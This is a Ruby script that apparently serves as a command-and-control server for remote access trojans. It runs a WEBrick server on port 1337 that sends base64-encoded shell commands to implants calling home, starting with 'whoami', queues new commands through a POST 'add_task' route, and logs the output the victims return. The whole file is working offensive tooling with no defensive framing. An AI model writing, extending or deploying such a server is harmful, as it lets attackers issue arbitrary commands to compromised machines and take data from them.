require 'webrick'
require 'base64'
include WEBrick

# Uncomment the following patch to reduce console logs
module WEBrick
  class HTTPServer
    def access_log(a, b, c)
      nil
    end
  end
end

server = WEBrick::HTTPServer.new :Port => 1337

# create a global var for the current commands.
$commands = {}

class RestServlet < HTTPServlet::AbstractServlet
 def do_GET(req,res)
   rat = req.path[1..-1].split('/')[1]
   if $commands[rat] == '' then
     res.body = ''
   else
     #set command to whoami if it's our first time seeing this RAT ID call home
     if $commands[rat] == nil then
       $commands[rat] = "whoami"
     end
     #send RAT the current command
     task_id = (0...5).map{(97+ rand(26)).chr}.join
     puts "sending '#{$commands[rat]}' command to rat:#{rat} via task_id:#{task_id}"
     res.body = "#{task_id}:#{Base64.encode64($commands[rat])}"
     $commands[rat] = ''
   end
 end

 def do_POST(req,res)
   id = req.path[1..-1].split('/')[1]
   verb = req.path[1..-1].split('/')[2]
   #allow us to change the command with a special POST request
   #curl -X POST -d 'id' http://localhost:1337/rats/rat123/add_task
   if verb == 'add_task' then
     puts "scheduling '#{req.body}' command for rat:#{id}"
     $commands[id] = req.body
   else
     puts "task_id #{id} responded with #{Base64.decode64(req.body)}"
     res.body = 'success'
   end
 end
end

#send all trafic to our servlet
server.mount('/', RestServlet)
#define a trap to exit on CTRL-C
trap 'INT' do server.shutdown end
#start the Station!
server.start
